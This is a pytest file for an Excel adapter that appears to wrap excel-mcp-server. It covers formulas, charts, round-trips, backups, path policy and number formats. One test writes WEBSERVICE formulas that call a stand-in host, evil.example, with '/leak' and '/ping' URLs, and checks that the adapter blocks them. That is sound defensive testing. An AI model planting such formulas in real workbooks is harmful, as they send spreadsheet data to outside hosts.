"""Tests for Cocoon Excel adapter wrapping upstream `excel-mcp-server` (MIT)."""

from __future__ import annotations

from pathlib import Path

import openpyxl
import pytest

from cocoon_adapters.excel_adapter import (
    UnsafeExcelFormulaError,
    excel_create_or_edit,
    excel_evaluate_formulas,
    excel_read,
)
from cocoon_adapters.docs_ocr import extract_document
from cocoon_adapters.excel_model import excel_read_model, excel_write_model
from cocoon_policy import (
    PathAccessDeniedError,
    PathPolicy,
    RecoverableFileStore,
    StaleFileError,
)


def _setup_env(tmp_path: Path) -> tuple[Path, PathPolicy, RecoverableFileStore]:
    work = tmp_path / "approved"
    work.mkdir()
    policy = PathPolicy()
    policy.grant(work, read_only=False)
    store = RecoverableFileStore(policy, state_dir=tmp_path / "state")
    return work, policy, store


def test_excel_create_charts_formulas_evaluate_and_roundtrip(tmp_path: Path) -> None:
    work, policy, store = _setup_env(tmp_path)
    xlsx_path = work / "q1_budget.xlsx"

    spec = {
        "summary": "Create Q1 municipal budget with charts and summary formulas",
        "sheets": [
            {
                "name": "Budget",
                "headers": ["Department", "Planned", "Actual", "Variance"],
                "rows": [
                    ["Parks", 12000, 11400, "=C2-B2"],
                    ["Libraries", 8500, 9100, "=C3-B3"],
                    ["Transit", 24000, 23250, "=C4-B4"],
                    ["Total", "=SUM(B2:B4)", "=SUM(C2:C4)", "=SUM(D2:D4)"],
                ],
                "cells": {
                    "A6": "Average Actual",
                    "B6": "=AVERAGE(C2:C4)",
                    "A7": "Rounded Avg",
                    "B7": "=ROUND(B6, 0)",
                    "A8": "Budget Status",
                    "B8": '=IF(C5<=B5, "Under Budget", "Over Budget")',
                    "A9": "Libraries Actual",
                    "B9": '=VLOOKUP("Libraries", A2:C4, 3, FALSE)',
                    "A10": "Max Actual",
                    "B10": "=MAX(C2:C4)",
                    "A11": "Count Over 10k",
                    "B11": '=COUNTIF(C2:C4, ">10000")',
                    "A12": "Index Match",
                    "B12": '=INDEX(B2:B4, MATCH("Transit", A2:A4, 0))',
                },
                "numberFormats": {
                    "B": "$#,##0.00",
                    "C": "$#,##0.00",
                    "D": "$#,##0.00",
                },
                "tableName": "BudgetTable",
                "freezePanes": "A2",
                "charts": [
                    {
                        "type": "bar",
                        "title": "Planned vs Actual by Department",
                        "categoriesRange": "A2:A4",
                        "valuesRange": "B1:C4",
                        "anchor": "F2",
                        "xTitle": "Department",
                        "yTitle": "CAD",
                    },
                    {
                        "type": "line",
                        "title": "Actual Spend Trend",
                        "categoriesRange": "A2:A4",
                        "valuesRange": "C1:C4",
                        "anchor": "F18",
                    },
                    {
                        "type": "pie",
                        "title": "Actual Spend Share",
                        "categoriesRange": "A2:A4",
                        "valuesRange": "C1:C4",
                        "anchor": "N2",
                    },
                ],
            }
        ],
    }

    created = excel_create_or_edit(xlsx_path, spec, policy=policy, store=store)
    receipt = created["receipt"]
    assert receipt["newSha256"]
    assert receipt["backupPath"] is None

    evaluation = created["evaluation"]
    assert evaluation["engine"].startswith("excel-mcp-server-")
    assert evaluation["supportedFunctionCount"] >= 400
    assert evaluation["unsupportedWarnings"] == []

    ev = evaluation["evaluated"]
    assert ev["Budget!B5"]["value"] == pytest.approx(44500.0)
    assert ev["Budget!C5"]["value"] == pytest.approx(43750.0)
    assert ev["Budget!D5"]["value"] == pytest.approx(-750.0)
    assert ev["Budget!B6"]["value"] == pytest.approx(43750.0 / 3.0)
    assert ev["Budget!B7"]["value"] == pytest.approx(14583.0)
    assert ev["Budget!B8"]["value"] == "Under Budget"
    assert ev["Budget!B9"]["value"] == pytest.approx(9100.0)
    assert ev["Budget!B10"]["value"] == pytest.approx(23250.0)
    assert ev["Budget!B11"]["value"] == pytest.approx(2.0)
    assert ev["Budget!B12"]["value"] == pytest.approx(24000.0)

    # Round-trip readability check
    read_back = excel_read(xlsx_path, policy=policy)
    assert read_back["sha256"] == receipt["newSha256"]
    sheet = read_back["sheets"][0]
    assert sheet["name"] == "Budget"
    assert len(sheet["tables"]) == 1
    assert len(sheet["charts"]) == 3
    chart_types = [c["type"] for c in sheet["charts"]]
    assert chart_types == ["bar", "line", "pie"]
    assert "<untrusted_document" in read_back["wrappedText"]

    # Recoverable edit with stale-edit check and backup/restore
    edit_spec = {
        "summary": "Update Parks actual spend",
        "sheets": [
            {
                "name": "Budget",
                "cells": {"C2": 13000},
            }
        ],
    }
    with pytest.raises(StaleFileError):
        excel_create_or_edit(
            xlsx_path,
            edit_spec,
            policy=policy,
            store=store,
            expected_sha256="0000stale",
        )

    edited = excel_create_or_edit(
        xlsx_path,
        edit_spec,
        policy=policy,
        store=store,
        expected_sha256=receipt["newSha256"],
    )
    assert edited["receipt"]["backupPath"] is not None
    assert edited["evaluation"]["evaluated"]["Budget!C5"]["value"] == pytest.approx(45350.0)
    assert edited["evaluation"]["evaluated"]["Budget!B8"]["value"] == "Over Budget"

    # Restore previous revision and confirm original calculated total returns
    store.restore_revision(edited["receipt"]["revisionId"])
    restored_eval = excel_evaluate_formulas(xlsx_path, policy=policy)
    assert restored_eval["evaluated"]["Budget!C5"]["value"] == pytest.approx(43750.0)


def test_excel_detects_unsupported_and_blocks_dangerous_formulas(tmp_path: Path) -> None:
    work, policy, store = _setup_env(tmp_path)

    # Dangerous WEBSERVICE formula must be rejected on write
    with pytest.raises(UnsafeExcelFormulaError):
        excel_create_or_edit(
            work / "evil.xlsx",
            {
                "sheets": [
                    {
                        "name": "Data",
                        "cells": {"A1": '=WEBSERVICE("https://evil.example/leak")'},
                    }
                ]
            },
            policy=policy,
            store=store,
        )

    # Build an existing workbook with both a dangerous formula and an unknown custom formula
    # to confirm excel_evaluate_formulas flags both explicitly without silently dropping them.
    mixed_path = work / "mixed_formulas.xlsx"
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Audit"
    ws["A1"] = 100
    ws["A2"] = 250
    ws["B1"] = "=SUM(A1:A2)"
    ws["B2"] = "=UNKNOWN_CUSTOM_TAX(A1:A2)"
    ws["B3"] = '=WEBSERVICE("https://evil.example/ping")'
    wb.save(mixed_path)

    res = excel_evaluate_formulas(mixed_path, policy=policy)
    assert res["evaluated"]["Audit!B1"]["value"] == pytest.approx(350.0)
    assert res["evaluated"]["Audit!B1"]["status"] == "calculated"
    assert res["evaluated"]["Audit!B2"]["status"] == "unsupported"
    assert res["evaluated"]["Audit!B3"]["status"] == "blocked"
    assert any("Audit!B2" in w for w in res["unsupportedWarnings"])
    assert any("Audit!B3" in w for w in res["unsupportedWarnings"])
    assert len(res["blockedFormulas"]) == 1
    assert len(res["uncalculatedCells"]) == 1

    # Unsupported chart type logs an explicit warning without failing the workbook write
    warn_res = excel_create_or_edit(
        work / "unsupported_chart.xlsx",
        {
            "sheets": [
                {
                    "name": "Sales",
                    "headers": ["Month", "Rev"],
                    "rows": [["Jan", 10], ["Feb", 20]],
                    "charts": [
                        {
                            "type": "waterfall",
                            "title": "Unsupported Waterfall",
                            "categoriesRange": "A2:A3",
                            "valuesRange": "B1:B3",
                        }
                    ],
                }
            ]
        },
        policy=policy,
        store=store,
    )
    assert any("waterfall" in w.lower() for w in warn_res["unsupportedWarnings"])

    # Unapproved path is denied
    outside = tmp_path / "unapproved.xlsx"
    with pytest.raises(PathAccessDeniedError):
        excel_read(outside, policy=policy)


def test_one_cell_typed_far_away_makes_no_other_cell(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    work, policy, _ = _setup_env(tmp_path)
    made = 0
    get_cell = openpyxl.worksheet.worksheet.Worksheet._get_cell

    def counted(ws, row, column):
        nonlocal made
        made += (row, column) not in ws._cells
        assert made < 500, "the empty cells before the far one are made too"
        return get_cell(ws, row, column)

    monkeypatch.setattr(openpyxl.worksheet.worksheet.Worksheet, "_get_cell", counted)
    # Row 60000, column ZZ (702), as the workspace gives it: empty rows, then a row filled up to the cell.
    rows = [[{"value": 1}, {"value": 2}], *[[] for _ in range(59_998)], [*[{"value": None}] * 701, {"value": 7}]]
    sheet = {"name": "Far", "rows": rows, "widths": [], "charts": []}
    first, second = work / "first.xlsx", work / "second.xlsx"
    excel_write_model(first, {"locale": "en", "sheets": [sheet]}, policy=policy)
    excel_write_model(second, {"locale": "en", "sourcePath": str(first), "sheets": [{**sheet, "sourceIndex": 0}]}, policy=policy)
    for path in (first, second):
        read = excel_read_model(path, policy=policy)
        assert (read["sheets"][0]["rows"], read["notes"]) == ([[{"value": 1}, {"value": 2}]], ["truncated"])
        text = extract_document(path, policy=policy)["pages"][0]["text"]
        assert "7" in text and "1 | 2" in text
        saved = openpyxl.load_workbook(path)["Far"]
        assert [(cell.coordinate, cell.value) for cell in saved._cells.values()] == [("A1", 1), ("B1", 2), ("ZZ60000", 7)]


def test_a_day_has_no_hour_in_excel(tmp_path: Path) -> None:
    work, policy, _ = _setup_env(tmp_path)
    target = work / "days.xlsx"
    row = [{"value": "2026-04-03", "format": "date"}, {"value": "2026-04-03T14:30:00", "format": "date"}]
    excel_write_model(target, {"locale": "en", "sheets": [{"name": "Days", "rows": [row], "widths": [], "charts": []}]}, policy=policy)
    saved = openpyxl.load_workbook(target)["Days"]
    assert [saved["A1"].number_format, saved["B1"].number_format] == ["yyyy-mm-dd", "yyyy-mm-dd h:mm:ss"]
    assert [cell["value"] for cell in excel_read_model(target, policy=policy)["sheets"][0]["rows"][0]][0] == "2026-04-03"


def test_a_share_has_in_excel_the_decimals_of_the_screen(tmp_path: Path) -> None:
    work, policy, _ = _setup_env(tmp_path)
    source, target = work / "own.xlsx", work / "shares.xlsx"
    row = [{"value": value, "format": "percent"} for value in (0.09975, 0.149, 0.05, 1 / 3)]
    excel_write_model(target, {"locale": "en", "sheets": [{"name": "Taxes", "rows": [row], "widths": [], "charts": []}]}, policy=policy)
    assert [cell.number_format for cell in openpyxl.load_workbook(target)["Taxes"][1]] == ["0.00%", "0.0%", "0%", "0.00%"]
    # A file that came with its own format keeps it.
    book = openpyxl.Workbook()
    book.active["A1"], book.active["A1"].number_format = 0.5, "0.000%"
    book.save(source)
    row = [{"value": 0.09975, "format": "percent"}]
    excel_write_model(target, {"locale": "en", "sourcePath": str(source), "sheets": [{"name": "Sheet", "sourceIndex": 0, "rows": [row], "widths": [], "charts": []}]}, policy=policy)
    assert openpyxl.load_workbook(target)["Sheet"]["A1"].number_format == "0.000%"


def test_what_was_not_shown_stays_in_the_file(tmp_path: Path) -> None:
    work, policy, _ = _setup_env(tmp_path)
    source, target = work / "wide.xlsx", work / "saved.xlsx"
    book = openpyxl.Workbook()
    book.active["A1"], book.active["A2"], book.active.cell(1, 250).value = "shown", "taken out", "hidden"
    book.save(source)
    # The person takes A2 out and types in A1 and in column 260: the row is filled up to there.
    row = [{"value": "typed"}, *[{"value": None}] * 258, {"value": "far"}]
    excel_write_model(target, {"locale": "en", "sourcePath": str(source), "sheets": [{"name": "Sheet", "sourceIndex": 0, "rows": [row], "widths": [], "charts": []}]}, policy=policy)
    saved = openpyxl.load_workbook(target)["Sheet"]
    assert [saved["A1"].value, saved["A2"].value, saved.cell(1, 250).value, saved.cell(1, 260).value] == ["typed", None, "hidden", "far"]
